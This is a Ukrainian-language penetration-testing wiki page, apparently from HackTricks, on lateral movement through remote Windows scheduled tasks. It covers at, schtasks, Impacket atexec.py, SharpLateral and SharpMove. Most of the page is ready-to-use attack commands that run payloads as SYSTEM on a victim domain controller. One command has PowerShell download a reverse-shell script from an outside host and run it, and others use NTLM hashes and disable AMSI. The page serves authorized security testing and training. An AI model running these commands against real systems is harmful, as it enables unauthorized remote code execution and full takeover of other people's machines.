# AtExec / SchtasksExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works"></span>Як це працює

Маючи адміністративний доступ до хоста Windows, оператор може віддалено створити й запустити заплановане завдання. Параметр `/S` задає віддалений хост, `/U` і `/P` за потреби вказують облікові дані для створення завдання, а `/RU` задає обліковий запис, від імені якого виконується завдання. Команда, вказана в `/TR`, має існувати у віддаленій системі.<sup>[[1]](#references)</sup>

Стара команда `at` також може запланувати команду на віддаленому хості, якщо запущено службу Schedule. Заплановані завдання виконуються від імені облікового запису служби, яким зазвичай є `SYSTEM`:<sup>[[5]](#references)</sup>

```cmd
at \\victim 23:00 shutdown -r
```

Створіть завдання, а потім запустіть його:

```bash
schtasks /create /S <VICTIM> /TN <TASK_NAME> /TR C:\path\executable.exe /SC ONCE /ST 23:00 /RU SYSTEM
schtasks /run /S <VICTIM> /TN <TASK_NAME>
```

Наприклад:

```bash
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Для повторюваного щотижневого завдання використовуйте дійсний щотижневий розклад і явно вкажіть день:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC WEEKLY /D MON /ST 23:00 /RU SYSTEM /TN MyWeeklyTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyWeeklyTask
```

Дія завдання також може безпосередньо запускати PowerShell. У наведеному нижче прикладі з лабораторної роботи завантажується й запускається скрипт; розміщуйте корисне навантаження лише в інфраструктурі, використання якої дозволено під час оцінювання:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/InvokePowerShellTcp.ps1')\""
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

`atexec.py` з Impacket автоматизує віддалене виконання команд через службу Task Scheduler і підтримує автентифікацію за паролем, NTLM-хешем або Kerberos.<sup>[[2]](#references)</sup>

```bash
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami
```

### <span class="translation-source-anchor" id="impacket-atexec-via-smb"></span>Impacket `atexec` через SMB

Виконуйте команди через планувальник завдань (за допомогою _\pipe\atsvc_ через SMB).\
У **kali** він розташований у /usr/share/doc/python3-impacket/examples/

```bash
./atexec.py [[domain/]username[:password]@]<targetName or address> "command"
./atexec.py -hashes <LM:NT> administrator@10.10.10.175 "whoami"
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral і SharpMove

SharpLateral надає метод виконання через заплановане завдання:<sup>[[3]](#references)</sup>

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

SharpMove пропонує іншу реалізацію через Task Scheduler:<sup>[[4]](#references)</sup>

```bash
SharpMove.exe action=taskscheduler computername=remote.host.local command="C:\windows\temp\payload.exe" taskname=Debug amsi=true username=domain\\user password=password
```

Докладніше про [**використання schtasks із silver tickets — тут**](../active-directory-methodology/silver-ticket.md#host).

Після використання видаліть тестові завдання:

```bash
schtasks /delete /S <VICTIM> /TN <TASK_NAME> /F
```

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Microsoft Learn — створення schtasks](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create)
- [2] [Fortra Impacket — atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [3] [SharpLateral](https://github.com/mertdas/SharpLateral)
- [4] [SharpMove](https://github.com/0xthirteen/SharpMove)
- [5] [Microsoft Learn — команда `at`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/at)

{{#include ../../banners/hacktricks-training.md}}
